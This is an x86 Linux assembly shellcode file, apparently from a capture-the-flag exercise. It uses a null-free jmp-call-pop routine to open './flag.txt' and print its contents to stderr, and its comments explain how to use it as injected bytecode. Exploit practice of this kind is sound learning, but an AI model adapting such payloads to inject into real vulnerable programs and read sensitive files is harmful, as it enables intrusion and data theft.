SECTION .text
global _start


_start:
    jmp _end
_open:
	pop esi	        
	xor eax, eax
	xor ebx, ebx
	xor ecx, ecx
	xor edx, edx
	add al, 0x5
	add al, 0x5
	;mov [esi+eax], bl ;add null byte to end of string, uncomment if using as bytecode in program
	mov al, 0x5
	mov ebx, esi
	int 0x80
	mov edi, eax
	sub esp, 0x10
_read:
	xor eax, eax
	xor ebx, ebx
	xor ecx, ecx
	xor edx, edx
	mov al, 0x3
	mov ebx, edi
	mov ecx, esp
	add edx, 0x5
	add edx, 0x5
	int 0x80
	test eax, eax
	jle _exit
_write:
	mov edx, eax
	xor eax, eax
	xor ebx, ebx
	xor ecx, ecx
	mov al, 0x4
	inc ebx
	inc ebx
	mov ecx, esp
	int 0x80
	jmp _read
_exit:
	xor eax, eax
	xor ebx, ebx
	inc eax
	int 0x80
_end:
    call _open
	db './flag.txt', 0 ; comment out if running as bytecode in program, replace with ./flag.txt at end of bytecode
